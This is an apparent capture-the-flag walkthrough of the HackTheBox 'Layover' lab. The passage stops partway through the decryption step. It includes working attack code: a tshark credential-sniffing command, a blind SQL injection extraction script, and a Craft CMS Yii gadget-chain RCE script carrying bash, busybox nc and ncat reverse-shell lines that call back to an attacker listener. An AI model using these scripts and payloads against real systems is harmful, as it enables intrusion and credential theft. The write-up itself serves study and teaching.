---
layout: writeup-layout.njk
title: "HTB Season 12: Layover — Full Walkthrough"
icon: "/img/layover/layover.webp"
date: 2026-11-28
category: BOOT2ROOT
tags: ["writeups", "htb", "boot2root", "wifi-sniffing", "craft-cms", "yii-rce", "cups", "privesc"]
tldr: "Starting with the supplied contractor account, we access the workstation over RDP, identify virtual Wi-Fi interfaces, and capture a plaintext HTTP login submitted over an open network. The captured account provides access to Craft CMS 5.9.8, where the notes document Boolean-based SQL injection and an authenticated Yii behavior-configuration RCE path. After obtaining a www-data shell, we read application configuration, decrypt a stored mail-relay password with Craft’s native security API, and authenticate as aporter over SSH. A CUPS-related local privilege-escalation attempt then reaches root in the recorded lab output; attribution of that final path to CVE-2026-34990 remains unconfirmed because the displayed script and package evidence do not fully match the advisory."
description: "Evidence-led walkthrough of HackTheBox Layover (Medium): open Wi-Fi traffic exposure, Craft CMS SQL injection and authenticated Yii behavior-configuration RCE, application-secret decryption, SSH lateral movement, and a CUPS-related local privilege-escalation path."
---

| Field | Detail |
|---|---|
| **Author** | r3yshellz |
| **Platform / Difficulty** | HackTheBox Machine — Medium (845 xp) — Linux |
| **Machine Author** | TRX |
| **Core Techniques** | Open Wi-Fi Traffic Capture → Craft CMS Boolean-based SQLi (`CVE-2026-31858`) → Authenticated Yii Behavior-Configuration RCE (`CVE-2026-44011`, advisory mapping) → `.env` Secret Decryption → SSH as `aporter` → CUPS-related Local Privilege Escalation (CVE attribution unconfirmed) |


### Attack Chain Overview

```mermaid
graph LR
    A["Supplied contractor credentials"] --> B["RDP access<br/>sudo-capable session"]
    B --> C["Enable Wi-Fi<br/>wlan2 / wlan3"]
    C --> D["Open SSID found<br/>HTB International WiFi"]
    D --> E["Monitor mode sniffing<br/>wlan3"]
    E --> F["Plaintext creds captured<br/>jenny:(redacted)"]
    F --> G["Craft CMS /admin login"]
    G --> H["Blind SQLi<br/>CVE-2026-31858 (rabbit hole)"]
    G --> I["Yii Gadget Chain RCE<br/>reverse shell as www-data"]
    I --> J["Read .env<br/>CRAFT_SECURITY_KEY leak"]
    J --> K["Decrypt mailRelayPassword<br/>(redacted)"]
    K --> L["SSH as aporter<br/>user.txt"]
    L --> M["CUPS-related IPP token path<br/>CVE mapping unconfirmed"]
    M --> N["Arbitrary write to sudoers.d<br/>root.txt 🏁"]
```
### <svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 6h16M4 12h12M4 18h16"/></svg> Simple Explanation

The lab begins with a contractor workstation reachable over RDP. Its virtual Wi-Fi interfaces expose an open wireless network, and a captured HTTP POST reveals a plaintext login submitted to the airport portal. That account grants access to the Craft CMS control panel. The notes then document a Boolean-based SQL injection path and a separate authenticated Yii object-configuration path that leads to a `www-data` shell. From that shell, the application configuration key is used with Craft’s own decryption API to recover a stored mail-relay password, which is then accepted for SSH access as `aporter`. Finally, a CUPS-related IPP path is used in the lab to obtain root. The exact CVE attribution for that final step is left unconfirmed because the displayed exploit code and package evidence do not fully match the published advisory.

---

## 1. Challenge Description

Machine Information

As is common in real life pentests, you will start the Layover box with credentials for the following account contractor / Contractor2026!

**Initial access info:**

| Component | Detail |
|---|---|
| Target | `10.129.247.82` (Layover, HTB) |
| Initial access | `contractor` / `Contractor2026!` |
| Note | No challenge files were provided — just the credentials above, typical of a real-world pentest simulation |

## 2. Concepts You Need to Understand

- **Open Wireless Network Sniffing:** A Wi-Fi network without encryption (no WPA2/WPA3) means all the traffic flowing through it can be read by anyone within signal range. The analogy: talking through a megaphone in an open field — anyone nearby can hear the conversation, including a password "shouted" through a plaintext HTTP request.
- **Blind SQL Injection (Boolean-based):** A technique for stealing database data without seeing the query result directly — all you get back is a "True/False" answer, which you use to reconstruct the data character by character, like a game of 20 questions played thousands of times in a row.
- **Authenticated Yii Behavior-Configuration RCE:** Craft CMS uses Yii object-configuration mechanisms to construct application objects. The documented payload supplies an `AttributeTypecastBehavior` configuration and event-related settings through the Craft CMS element-search request. The relevant advisory describes an input-handling flaw in a Yii object-creation path. The evidence supports describing this as authenticated remote code execution through unsafe behavior configuration; calling it generic deserialization or SSTI would be imprecise.
- **Secrets-in-.env / Encryption Key Exposure:** Many applications store a `SECURITY_KEY` in a `.env` file to encrypt sensitive data in the database. The problem: once an attacker can read the server's filesystem (via RCE), that key gets read too — so the encryption in the database becomes pointless, because the lock and the key are kept in the same drawer.
- **CUPS IPP Token Disclosure and File-Overwrite Path:** The CVE-2026-34990 advisory describes a local authentication-coercion issue in CUPS, followed by a printer configuration that uses `printer-is-shared=true` to persist a `file:///...` queue and overwrite a file as root. The lab output records a token capture and successful root verification, but the script excerpt shown later does not set `printer-is-shared=true`, and the installed CUPS daemon package version is not shown. Therefore, the observed CUPS-related root path is documented, while attribution to CVE-2026-34990 remains unconfirmed.

## 3. Reconstructing the Thought Process (Recon & Analysis)

**What I saw first:** Given the credential `contractor / Contractor2026!` right from the start, and the nmap results only showed 2 open ports: SSH (22) and RDP (3389).

**Initial hypothesis:** Since SSH likely needs a different credential or key, RDP is the main way in with the credential we already have — and once inside, there's probably something on this workstation that leads to another network (given the "Layover"/airport theme).

**Why this hypothesis makes sense:** The challenge name and the "contractor in an airside environment" scenario usually come with a workstation connected to an extra operational network beyond the normal office network — so there's likely an additional network interface that needs to be enabled first.

#### Step 1 — RECONNAISSANCE
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Map out the network layout on the target

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ sudo nmap -sCV <TARGET-IP>
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-11-28 10:51 +0000
Nmap scan report for 10.129.247.82 (10.129.247.82)
Host is up (0.23s latency).
Not shown: 998 closed tcp ports (reset)
PORT     STATE SERVICE       VERSION
22/tcp   open  ssh           OpenSSH 9.6p1 Ubuntu 3ubuntu13.19 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
|_  256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
3389/tcp open  ms-wbt-server Microsoft Terminal Service
Service Info: OSs: Linux, Windows; CPE: cpe:/o:linux:linux_kernel, cpe:/o:microsoft:windows

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 26.11 seconds

```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
Two open ports here: SSH 22 and 3389 ms-wbt-server
- Port 22 SSH isn't accessible right now, since we don't have the credential it needs — trying it now would just fail with the current credential. Maybe later on, after a few more stages, we'll find a way in.
- Port 3389 RDP makes sense to access since we were given an initial credential, and sure enough, it works.

#### Step 2 — Enumeration on RDP Access
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find a vulnerability we can escalate later

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ xfreerdp /v:<TARGET-IP> /u:contractor /p:Contractor2026!
```
- To get the RDP view
```bash
sudo su
```
- We can access this terminal as root using the credential we have!
```bash
ip a
```
- The goal is to see what networks this terminal is connected to

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

![RDP Interface Initial Access](/img/layover/step2.webp)

```text
1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
    link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
    inet 127.0.0.1/8 scope host lo
       valid_lft forever preferred_lft forever
    inet6 ::1/128 scope host 
       valid_lft forever preferred_lft forever
6: wlan2: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
    link/ether 02:00:00:00:02:00 brd ff:ff:ff:ff:ff:ff
7: wlan3: <NO-CARRIER,BROADCAST,MULTICAST,UP> mtu 1500 qdisc noqueue state DOWN group default qlen 1000
    link/ether 02:00:00:00:03:00 brd ff:ff:ff:ff:ff:ff
10: eth0@if11: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc noqueue state UP group default qlen 1000
    link/ether 00:16:3e:83:ea:41 brd ff:ff:ff:ff:ff:ff link-netnsid 0
    inet 10.159.143.45/24 metric 100 brd 10.159.143.255 scope global dynamic eth0
       valid_lft 3191sec preferred_lft 3191sec
    inet6 fd42:3ff5:6554:20e5:216:3eff:fe83:ea41/64 scope global mngtmpaddr noprefixroute 
       valid_lft forever preferred_lft forever
    inet6 fe80::216:3eff:fe83:ea41/64 scope link 
       valid_lft forever preferred_lft forever
```
- The interface listing shows `eth0` with `10.159.143.45/24` and two virtual Wi-Fi interfaces, `wlan2` and `wlan3`, both in `DOWN` state. This is an observation from the workstation session; it does not, by itself, establish the routing relationship to the portal host.

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
The two Wi-Fi interfaces are worth investigating because they may provide connectivity to a separate wireless segment. At this point, that is a hypothesis, not yet a confirmed network relationship. The next scan checks whether either interface can see an access point.

**Address and host mapping from the recorded evidence:**

| Address | Evidence in this writeup | What can be stated safely |
|---|---|---|
| `10.129.247.82` | Nmap target and initial RDP target | HTB target address used for initial access. |
| `10.159.143.45/24` | `ip a` output for `eth0` inside the RDP session | Address assigned to the workstation interface shown in that session. The excerpt does not document its NAT or routing relationship to the other subnet. |
| `10.13.37.132` | Source IP in the captured HTTP POST | Source address of the packet carrying the `jenny` login submission; the excerpt does not independently identify the device owner. |
| `10.13.37.10` | Peer address of the reverse-shell connection and SSH destination | Portal host address used for the `aporter` SSH session. |
| `10.13.37.182:4444` | Callback address embedded in the RCE script | Listener/callback address configured in the script. |

These addresses appear in different network contexts. The evidence supports the roles listed above, but it does not include a complete routing table or network diagram proving every path between them.

#### Step 3 — Wi-Fi Enumeration & Association
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Enable the Wi-Fi network to get the context and data we need

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
ip link set wlan2 up
```
```bash
iw dev wlan2 scan
```
```bash
nmcli device wifi connect "HTB International WiFi"
```
- Activate the wifi from SSID

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
BSS 02:00:00:00:00:00(on wlan2)
	last seen: 3068.881s [boottime]
	TSF: 1795865117438888 usec (20785d, 11:25:17)
	freq: 2437.0
	beacon interval: 100 TUs
	capability: ESS ShortSlotTime (0x0401)
	signal: -30.00 dBm
	last seen: 0 ms ago
	Information elements from Probe Response frame:
	SSID: HTB International WiFi
	Supported rates: 1.0* 2.0* 5.5* 11.0* 6.0 9.0 12.0 18.0 
	DS Parameter set: channel 6
	ERP: Barker_Preamble_Mode
	Extended supported rates: 24.0 36.0 48.0 54.0 
	Supported operating classes:
		 * current operating class: 81
	Extended capabilities:
		 * Extended Channel Switching
		 * Multiple BSSID
		 * SSID List
		 * Operating Mode Notification
```
```text
Device 'wlan2' successfully activated with '21aeda90-8378-4f04-88f2-142d8d4a21de'.
```
![Website Interface](/img/layover/step3.webp)

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:**
The scan output identifies the SSID `HTB International WiFi` with a strong signal (`-30 dBm`) and no `Privacy` capability flag. That is consistent with an open access point rather than a WPA-protected network. The RDP-session browser also shows `http://portal.international.htb/miles/`. The capture in Step 5 later provides direct evidence that a plaintext HTTP login was observable; the scan alone does not prove that all traffic on the network is readable or that this access point provides a route to every internal host.

#### Step 4 — Website Enumeration
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Find out what we can do on the website, and hopefully find a flaw

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
- At first, when we access it, we only see a static website with no user input whatsoever for the HTB International Airport Portal

![Website Interface](/img/layover/step4a.webp)
- Static panel are show here

![Website Interface](/img/layover/step4b.webp)
- Tried common credentials on the "miles" login menu, and the result when using admin:admin

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**

![Website Interface](/img/layover/step4c.webp)
- The `admin:admin` login was accepted, but the notes record no useful follow-on access or escalation path from this panel.

![Website Interface](/img/layover/step4d.webp)
- While trying to manually enumerate the directories, I accidentally stumbled upon the admin login panel, but the credentials we used earlier don’t work here, and we don’t have any credentials—maybe there’s another way. 

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
The `/miles` panel does not provide any useful guidance on the next steps for this recorded attempt. On the other hand, the wireless scan results indicate that the access point is open. The next step is to test whether credentials are actually being transmitted in plain text, which we might be able to use to log in to the admin panel we encountered `/admin/login`. This conclusion must be based on packet evidence, not just on the fact that the network is open.


#### Step 5 — Internal Recon & Sniffing
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Prove that we can capture the credential needed for escalation

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
$ ip link set wlan3 down
$ iw dev wlan3 set type monitor
$ ip link set wlan3 up
$ iw dev wlan3 set channel 6
$ tshark -i wlan3 -a duration:120 -Y 'http.request.method=="POST"' -T fields -e ip.src -e http.request.full_uri -e urlencoded-form.key -e urlencoded-form.value
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
Running as user "root" and group "root". This could be dangerous.
Capturing on 'wlan3'
10.13.37.132	http://portal.international.htb/miles/login.php	username,password	jenny,<redacted>
1 packet captured
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
The capture contains one HTTP POST request to `/miles/login.php`, with `username` and `password` form fields. The recorded source IP is `10.13.37.132`, and the username is `jenny`; the password has been redacted. This is direct evidence that this particular login submission was observable in plaintext. Monitor mode allows the interface to receive wireless frames beyond traffic addressed to its own MAC address; it does not mean every packet in the area is automatically decrypted. The security issue demonstrated here is the combination of an open wireless network and an HTTP login request without TLS.

## 4. Exploitation / Solution

#### Step 6 — Web Exploitation (Craft CMS Exploitation)
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Authenticate to the Craft CMS control panel and assess the available attack surface

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
- During manual web-path enumeration on `http://portal.international.htb/`, the `/admin` control-panel endpoint was identified.
- The captured `jenny` credential was accepted by the Craft CMS `/admin` login, providing an authenticated control-panel session.

![Website Interface](/img/layover/step6a.webp)

![Website Interface](/img/layover/step6b.webp)
- The control-panel UI identified the application as Craft CMS `5.9.8`. This version falls within the affected range for CVE-2026-31858 (`>= 5.0.0-RC1` and `<= 5.9.8`); the advisory lists `5.9.9` as the patched release.
```bash
$ curl -i -s -b jar.txt -x socks5h://127.0.0.1:9050 \
  -X POST "http://portal.international.htb/index.php?p=admin/actions/element-search/search" \
  -H "X-CSRF-Token: <redacted-session-csrf-token>" \\
  -H "Content-Type: application/json" \
  -H "Accept: application/json" \
  -d '{"search":"","criteria":{"orderBy":"id"}}'
```
- PoC to prove the Blind SQLi exists in this version

> Blind SQLi Exploitation, I used this Python script format for the SQLi
Step 1 is to know the architecture for the db
```python
#!/usr/bin/env python3
import subprocess

URL   = "http://portal.international.htb/index.php?p=admin/actions/element-search/search"
TOKEN   = "<redacted-session-csrf-token>"
JAR   = "jar.txt"
CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789$./_-@!{}"

def request(where):
    r = subprocess.run(
        ["curl","-s","-w","\n@@@%{http_code}",
         "-b",JAR,"-x","socks5h://127.0.0.1:9050",
         "-X","POST",URL,
         "-H",f"X-CSRF-Token: {TOKEN}","-H","Accept: application/json",
         "--data-urlencode","elementType=craft\\elements\\User",
         "--data-urlencode","siteId=1",
         "--data-urlencode","search=",
         "--data-urlencode",f"criteria[where]={where}"],
        capture_output=True, text=True)
    body, _, code = r.stdout.rpartition("@@@")
    return code.strip(), body

def true(cond):
    code, body = request(f"1=1 AND ({cond})")
    if code == "500":
        raise RuntimeError("SQL error on condition: " + cond)
    return '"elements":[{' in body

def extract(expr, maxlen=200):
    out = ""
    for i in range(1, maxlen+1):
        for c in CHARS:
            if true(f"ASCII(SUBSTRING(({expr}),{i},1))={ord(c)}"):
                out += c
                print("\r[+] " + out, end="", flush=True)
                break
        else:
            break
    print()
    return out

print("[*] sanity 1=1 ->", true("1=1"))   # should be True
print("[*] sanity 1=2 ->", true("1=2"))   # should be False

print("[ver]        ", extract("SELECT VERSION()", 15))
print("[db]         ", extract("SELECT database()", 30))
print("[tables]     ", extract("SELECT GROUP_CONCAT(table_name) FROM information_schema.tables WHERE table_schema=database()", 400))
print("[user_tbl]   ", extract("SELECT table_name FROM information_schema.tables WHERE table_schema=database() AND table_name LIKE '%user%' LIMIT 1", 40))
```
> Step 2 Search for important table
add this line code
```python
print("[*] Finding user-related tables...")
print("[user_tbl1] ", extract(
    "SELECT table_name FROM information_schema.tables "
    "WHERE table_schema=database() "
    "AND table_name LIKE '%users%' "
    "LIMIT 1",
    100
))

print("[user_tbl2] ", extract(
    "SELECT table_name FROM information_schema.tables "
    "WHERE table_schema=database() "
    "AND table_name LIKE '%user%' "
    "LIMIT 1 OFFSET 1",
    100
))

print("[entry_tbl] ", extract(
    "SELECT table_name FROM information_schema.tables "
    "WHERE table_schema=database() "
    "AND table_name LIKE '%elements%' "
    "LIMIT 1",
    100
))
```
> Step 3 find an interesting users
```python
print("[users] ", extract(
    "SELECT GROUP_CONCAT(username) FROM users",
    300
))
```
> Step 4 find the column of the table
```python
for n in range(1, 16):
    print(f"[col{n+1}] ", extract(
        f"SELECT column_name FROM information_schema.columns "
        f"WHERE table_schema=database() "
        f"AND table_name='users' "
        f"ORDER BY ordinal_position LIMIT 1 OFFSET {n}",
        100
    ))
```
> Step 5 extract the password hash
```python
print("[admin_hash] ", extract(
    "SELECT password FROM users "
    "WHERE username='admin' LIMIT 1",
    200
))
```

> Trying Remote Code Execution (RCE) via Yii Gadget Chain
using this Python script
```python
import requests, re

base = 'http://portal.international.htb'
s = requests.Session()
s.headers.update({'User-Agent': 'Mozilla/5.0'})

r = s.get(base + '/admin/login', timeout=10)

csrf = re.search(
    r'name="CRAFT_CSRF_TOKEN" value="([^"]+)"',
    r.text.replace('\\"', '"')
).group(1)

s.post(
    base + '/index.php?p=admin/actions/users/login',
    json={
        'CRAFT_CSRF_TOKEN': csrf,
        'loginName': 'jenny',
        'password': '<redacted>'
    },
    headers={
        'X-CSRF-Token': csrf,
        'X-Requested-With': 'XMLHttpRequest',
        'Accept': 'application/json'
    },
    timeout=10
)

r2 = s.get(base + '/admin/dashboard', timeout=10)

csrf2 = re.search(
    r'csrfTokenValue":"([^"]+)"',
    r2.text
).group(1)

for cmd in [
    'bash -c "bash -i >& /dev/tcp/10.13.37.182/4444 0>&1"',
    'busybox nc 10.13.37.182 4444 -e /bin/bash',
    'ncat 10.13.37.182 4444 -e /bin/bash'
]:
    payload = {
        "elementType": "craft\\elements\\Category",
        "siteId": 1,
        "search": "",
        "condition": {
            "class": "craft\\elements\\conditions\\ElementCondition",
            "elementType": "craft\\elements\\Category",
            "fieldLayouts": [
                {
                    "as rce": {
                        "__class": "yii\\behaviors\\AttributeTypecastBehavior",
                        "__construct()": [
                            {
                                "attributeTypes": {
                                    "typecastBeforeSave": [
                                        "Psy\\Readline\\Hoa\\ConsoleProcessus",
                                        "execute"
                                    ]
                                },
                                "typecastBeforeSave": cmd
                            }
                        ]
                    },
                    "on *": "self::beforeSave"
                }
            ]
        },
        "CRAFT_CSRF_TOKEN": csrf2
    }

    try:
        pr = s.post(
            base + '/index.php?p=admin/actions/element-search/search',
            json=payload,
            headers={
                'X-CSRF-Token': csrf2,
                'X-Requested-With': 'XMLHttpRequest',
                'Accept': 'application/json'
            },
            timeout=8
        )

        print(cmd, pr.status_code)

    except Exception as e:
        print(
            cmd,
            'timeout (shell probably already popped)',
            type(e).__name__
        )
```
- Activate your listener in second terminal tab
- And execute python3 rce.py

> Post-Exploitation
Shell stabilization
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
CTRL+Z
stty raw -echo; fg + Enter twice
```
- This step to get a better reverse shell for execution

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
The request returned HTTP 500. The response is retained below as observed; it is not treated as proof of the exploit by itself.
```text
HTTP/1.1 500 Internal Server Error
Server: nginx/1.24.0 (Ubuntu)
Date: Sun, 27 Sep 2026 00:26:19 GMT
Content-Type: application/json; charset=UTF-8
Transfer-Encoding: chunked
Connection: keep-alive
Expires: 0
Pragma: no-cache
Cache-Control: no-cache, no-store, must-revalidate
X-Robots-Tag: none
Content-Security-Policy: frame-ancestors 'self'
X-Frame-Options: SAMEORIGIN
X-Content-Type-Options: nosniff
X-Powered-By: Craft CMS
Set-Cookie: <redacted-session-cookie>

{"name":"Exception","message":"A server error occurred.","code":0} 
```

- The response is an HTTP 500 from Craft CMS. This confirms that the request reached the application and resulted in a server-side error, but it does **not** prove SQL injection or remote code execution. The Boolean SQLi evidence is the separate `1=1` / `1=2` differential and the extraction output below. RCE is supported by the separate reverse-shell connection recorded later in this step.

> Blind SQLi process
```text
Step 1
sanity 1=1 -> True
sanity 1=2 -> False
[ver]       10.11.14-MariaD
[db]        craft
[tables]    searchindexqueue_fields
[user_tbl]  userpermissions_users

Step 2
we found users table
userpermissions_users
users
elements_owners

Step 3
[*] sanity 1=1 -> True
[*] sanity 1=2 -> False
[*] Finding user-related tables...
[+] admin
[users]  admin
we found admin!

Step 4
The notes report the following `users` columns:
users
├── id
├── photoId
├── affiliatedSiteId
├── active
├── pending
├── locked
├── suspended
├── admin
├── username     ← important
├── fullName
├── firstName
├── lastName
├── email
├── password     ← TARGET
└── lastLoginDate

Step 5
[*] sanity 1=1 -> True 
[*] sanity 1=2 -> False 
[*] Finding user-related tables... 
[+] $2y$13$ZdTZwteklJx2.z6sEY35pehuiOsB28y3sGJTNozu.xTpYRe4MCGg2 
[admin_hash] $2y$13$ZdTZwteklJx2.z6sEY35pehuiOsB28y3sGJTNozu.xTpYRe4MCGg2
```

The displayed `[tables]` value should not be interpreted as a complete table list. The `CHARS` string in the shown extractor does not include a comma, while `GROUP_CONCAT(table_name)` normally returns comma-separated values. Because extraction stops when no candidate character matches, the output can stop at the first comma. The later `LIKE` queries are separate attempts to identify additional table names.

**Reproducibility note:** The displayed column-enumeration code uses `range(1, 16)` and `OFFSET n`, which starts at offset 1 and therefore skips the first row (normally ordinal position 0). The output shown above includes `id` as the first column. As written, the code and output do not match. Verify the original command or script version before publishing this as a directly reproducible result; the writeup does not contain enough evidence to determine which version produced the displayed list.

The hash-cracking attempt was abandoned because it did not produce a usable credential.

> Got shell as www-data after exploitation
```text
contractor@airside-ws01:~$ nc -lvnp 4444
Listening on 0.0.0.0 4444
Connection received on 10.13.37.10 41010
id
uid=33(www-data) gid=33(www-data) groups=33(www-data)
whoami
www-data
```

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><rect x="7" y="7" width="10" height="10" rx="2"/><path d="M9 2v5M15 2v5M9 17v5M15 17v5M2 9h5M2 15h5M17 9h5M17 15h5"/></svg> Interpretation:** 
The Boolean-based SQLi path produced database-enumeration output, including the `admin` password hash. The hash-cracking attempt did not produce a credential and was abandoned. A separate request to the element-search endpoint was then used to test the Yii behavior-configuration path. The payload shown uses `yii\\behaviors\\AttributeTypecastBehavior`, a `fieldLayouts` configuration, and event-related settings. This is not SSTI. The closest matching vendor advisory is GHSA-qrgm-p9w5-rrfw, mapped to CVE-2026-44011, which describes authenticated RCE through an unsafe Yii object-creation path and affects Craft CMS 5.x versions below 5.9.18. Craft CMS 5.9.8 is within that affected range. The separate CVE-2026-25498 / GHSA-7jx7-3846-m7w7 advisory describes a different code path and affects versions below 5.8.22; it should not be used as the identifier for the payload documented here.

#### Step 7 — Configuration Dumping, Decryption, and Lateral Movement
**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><circle cx="12" cy="12" r="8"/><circle cx="12" cy="12" r="3"/></svg> Goal:** Enumerate the shell we got and look for the next escalation stage

**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M4 17l6-6-6-6M12 19h8"/></svg> Action:**
```bash
cat /var/www/portal/.env
ls /home
```
- Checking the standard config file and the /home folder to find out the victim user

```bash
cd /var/www/portal/
php -r '
define("CRAFT_BASE_PATH", "/var/www/portal");
require "vendor/autoload.php";
$dotenv = Dotenv\Dotenv::createImmutable("/var/www/portal"); 
$dotenv->safeLoad();
$app = require "vendor/craftcms/cms/bootstrap/console.php";
foreach ($app->getDb()->createCommand("SELECT * FROM htbairways_settings")->queryAll() as $r) print_r($r);
'
```
- This command is used to run PHP directly from the terminal to read the database config from the htbairways_settings table in the Craft CMS database.

```bash
php -r '
define("CRAFT_BASE_PATH", "/var/www/portal");
require "vendor/autoload.php";
$app = require "vendor/craftcms/cms/bootstrap/console.php";
$blob = "u0E7OgbBeWhhPn1HajsFMDg0ZDJhNzUwZTUyNGMxYjBlZDk0MGFkZWE5MmEyMzc0ZjhmMmM4OGNiNTRiNDAzZTA2YWFjM2U5OWU2YWIzMGUPrGNmIwqUOPL3Y0gahxRF5wvwsBHdA3Pf4+d1XnQ4I3W/cqDF7Pr/58qVfPoNl5w=";
echo $app->getSecurity()->decryptByKey(base64_decode($blob), "<redacted>") . "\n";
'
```
- We can see that mailRelayPassword isn't stored as plaintext, but as ciphertext (Base64). Craft CMS uses AES-256-CBC encryption keyed with the CRAFT_SECURITY_KEY we found in the .env file

```bash
ssh aporter@10.13.37.10
```
- Accessing SSH after getting the credential


**<svg class="writeup-svg-icon" viewBox="0 0 24 24" aria-hidden="true"><path d="M12 15V3m0 0l-4 4m4-4l4 4M4 17v2a2 2 0 002 2h12a2 2 0 002-2v-2"/></svg> Result:**
```text
# Read about configuration, here:
# https://craftcms.com/docs/5.x/configure.html

# The application ID used to to uniquely store session and cache data, mutex locks, and more
CRAFT_APP_ID=CraftCMS--41606de1-cf7a-4fc5-8b1e-6f746d801adf

# The environment Craft is currently running in (dev, staging, production, etc.)
CRAFT_ENVIRONMENT=production

# General settings
CRAFT_SECURITY_KEY=<redacted>
CRAFT_DEV_MODE=false
CRAFT_ALLOW_ADMIN_CHANGES=false
CRAFT_DISALLOW_ROBOTS=true

CRAFT_DB_DRIVER=mysql
CRAFT_DB_SERVER=127.0.0.1
CRAFT_DB_PORT=3306
CRAFT_DB_DATABASE=craft
CRAFT_DB_USER=craftuser
CRAFT_DB_PASSWORD=<redacted>
CRAFT_DB_TABLE_PREFIX=

PRIMARY_SITE_URL=http://portal.international.htb/
CRAFT_ENABLE_TWIG_SANDBOX=true

aporter
```
- The `.env` output exposes `CRAFT_SECURITY_KEY` and `CRAFT_DB_PASSWORD`. The home-directory listing and subsequent successful SSH session identify `aporter` as the account used for the next stage.

```text
Array
(
    [id] => 1
    [name] => mailRelayPassword
